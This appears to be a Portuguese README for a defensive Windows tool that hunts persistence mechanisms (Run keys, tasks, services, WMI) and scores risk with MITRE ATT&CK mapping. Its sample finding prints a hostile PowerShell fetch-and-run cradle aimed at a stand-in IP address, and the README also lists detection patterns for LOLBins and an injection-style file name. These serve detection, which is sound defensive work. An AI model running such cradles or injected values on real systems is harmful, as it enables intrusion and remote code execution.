# 🕵️ Persistence Hunter

> Caçador de **mecanismos de persistência no Windows** em Python, sem dependências externas.
> Ele encontra o que inicia sozinho na máquina, dá uma **nota de risco (0–100)** com o motivo de cada ponto e mapeia tudo no **MITRE ATT&CK**.

![CI](https://img.shields.io/badge/tests-25%20passing-brightgreen) ![Python](https://img.shields.io/badge/python-3.10%2B-blue) ![Stdlib only](https://img.shields.io/badge/deps-stdlib%20only-lightgrey) ![License](https://img.shields.io/badge/license-MIT-green)

![Relatório HTML](docs/screenshot.png)

## Por que isso importa

Depois de entrar numa máquina, o atacante quer **continuar lá depois do reboot**. Para isso ele usa sempre os mesmos lugares: chave Run, tarefa agendada, serviço, assinatura WMI… Em resposta a incidente, uma das primeiras perguntas é: *"o que roda sozinho nesta máquina e não deveria?"*

O Persistence Hunter responde a essa pergunta e **explica cada achado**:

```
[CRÍTICA] 100  Run Key     WindowsUpdater
           comando: powershell.exe -NoP -W Hidden -ExecutionPolicy Bypass -enc SQBFAFgAIAAo...
             - [+15] Usa LOLBin 'powershell.exe' para iniciar
             - [+30] Comando PowerShell ofuscado em Base64. Decodificado: IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/stage2.ps1')
             - [+15] Janela oculta (-WindowStyle Hidden)
             - [+25] Padrão de download/execução remota: 'IEX'
           MITRE:   T1547.001, T1059.001, T1027, T1564.003, T1105
```

## O que ele coleta

| Fonte | Onde | MITRE |
|---|---|---|
| Run Keys | `HKLM`/`HKCU` `Run`, `RunOnce`, `RunOnceEx`, `Policies\Explorer\Run`, `WOW6432Node` | T1547.001 |
| Pasta Inicializar | Do usuário e de todos os usuários (resolve o alvo dos `.lnk`) | T1547.001 |
| Tarefas agendadas | Todas, via `Get-ScheduledTask` | T1053.005 |
| Serviços | Todos, via `Win32_Service` | T1543.003 |
| Assinaturas WMI | `CommandLineEventConsumer` e `ActiveScriptEventConsumer` | T1546.003 |
| IFEO | Valor `Debugger` em *Image File Execution Options* | T1546.012 |
| Winlogon | Valores `Shell` e `Userinit` | T1547.004 |

## O que ele detecta

- **Local gravável pelo usuário**: AppData, Temp, `C:\Users\Public`, Downloads, Lixeira, PerfLogs, ProgramData
- **Disfarce (masquerading)**: `svchost.exe`, `lsass.exe` e outros fora de `System32` → T1036.005
- **LOLBins**: `mshta`, `regsvr32`, `rundll32`, `certutil`, `bitsadmin`, `msbuild`… → T1218.x
- **PowerShell ofuscado**: **decodifica o `-EncodedCommand`** e analisa o conteúdo → T1027
- **Download cradles**: `IEX`, `DownloadString`, `Invoke-WebRequest`, `Net.WebClient`, URLs → T1105
- **Squiblydoo**: `regsvr32 /i:http://... scrobj.dll` → T1218.010
- **Backdoor de acessibilidade**: `sethc.exe`/`utilman.exe` com debugger IFEO → T1546.008
- **Extensão dupla**: `Fatura.pdf.exe` → T1036.007
- **Nome aleatório**, **arquivo órfão**, **sem assinatura** ou **assinatura inválida**
- **Caminho de serviço sem aspas** com espaços (escalonamento de privilégio) → T1574.009
- **Winlogon** `Shell`/`Userinit` adulterados

Para reduzir falso positivo, apps assinados que vivem no AppData (OneDrive, Teams) recebem desconto. O desconto só vale para o **executável principal**: um `mshta.exe` assinado pela Microsoft não "limpa" o `.hta` malicioso que ele carrega.

## Como usar

```powershell
git clone https://github.com/joao-guilherm-dev/persistence-hunter
cd persistence-hunter

# Testar em qualquer SO com uma máquina "infectada" simulada
python -m phunter scan --demo --html relatorio.html

# Scan real (PowerShell como Administrador para ver tudo)
python -m phunter scan --verify-signatures --html relatorio.html --json achados.json
```

### Baseline: o que mudou desde ontem?

```powershell
python -m phunter baseline -o baseline.json        # máquina limpa / golden image
python -m phunter scan --baseline baseline.json    # depois: novas entradas ganham +20 e tag NOVO
```

As entradas **removidas** também aparecem, porque malware costuma apagar os próprios rastros.

### Allowlist

Para silenciar o que você já validou no seu ambiente, veja [`examples/allowlist.json`](examples/allowlist.json):

```powershell
python -m phunter scan --allowlist examples/allowlist.json
```

### Monitoramento agendado

Código de saída `2` = achado **alto/crítico**. Dá para agendar e alertar:

```powershell
python -m phunter scan --baseline C:\phunter\baseline.json --json C:\phunter\achados.json
if ($LASTEXITCODE -eq 2) { Write-EventLog -LogName Application -Source "PersistenceHunter" -EventId 4001 -EntryType Warning -Message "Persistência suspeita detectada" }
```

O JSON tem `uid`, `severity`, `score`, `reasons` e `mitre`, pronto para mandar a um SIEM (Splunk, Elastic, Sentinel).

## Arquitetura

```
phunter/
├── collectors/
│   ├── registry.py   # Run keys, Winlogon, IFEO (winreg)
│   ├── system.py     # Inicializar, tarefas, serviços, WMI (PowerShell → JSON)
│   ├── enrich.py     # existe? SHA-256, assinatura Authenticode
│   └── _ps.py        # execução segura de PowerShell
├── analyzer.py       # regras de pontuação + MITRE
├── baseline.py       # salvar / comparar estado
├── allowlist.py      # silenciar entradas conhecidas
├── report.py         # terminal, JSON e HTML
├── demo.py           # máquina simulada para testes
└── cli.py
```

### Decisões de segurança do próprio código

- **Nada vindo do sistema é concatenado em script PowerShell.** Nomes de arquivo podem ter sido criados pelo atacante (`a'; Remove-Item ...`), então eles vão por variável de ambiente em JSON e o PowerShell lê com `ConvertFrom-Json`.
- **O relatório HTML escapa tudo** (`html.escape`) e tem CSP restritiva. Um nome de tarefa como `<script>` não executa no navegador do analista. Há um teste só para isso.
- **Um coletor com falha não derruba o scan.** O erro é registrado e os outros coletores continuam.
- **A ferramenta é só leitura.** Ela não altera nem remove nada; a decisão fica com o analista.
- Objetos do PowerShell em vez de `schtasks /fo csv`, cujos cabeçalhos mudam conforme o idioma do Windows (pt-BR quebra o parsing).

## Testes

```bash
pip install -r requirements-dev.txt
python -m pytest -q
```

O CI roda em **Ubuntu e Windows** (Python 3.10 e 3.13). No Windows ele também faz um **scan real do runner** e publica o relatório como artefato.

## Roadmap

- [ ] Hives de outros usuários (`HKU\<SID>`), AppInit_DLLs, COM hijacking, Office add-ins
- [ ] Integração com VirusTotal pelo SHA-256 (opcional, com API key)
- [ ] Regras YARA nos binários apontados
- [ ] Exportar em formato Sigma/ECS

## Aviso

Ferramenta **defensiva** para administradores e analistas de segurança. Use apenas em máquinas que você administra ou tem autorização para analisar. A nota é uma heurística de triagem, não um veredito: confirme cada achado antes de agir.

---
Feito por **João Guilherme** · Sysadmin Windows · Automação, Cibersegurança e Dados
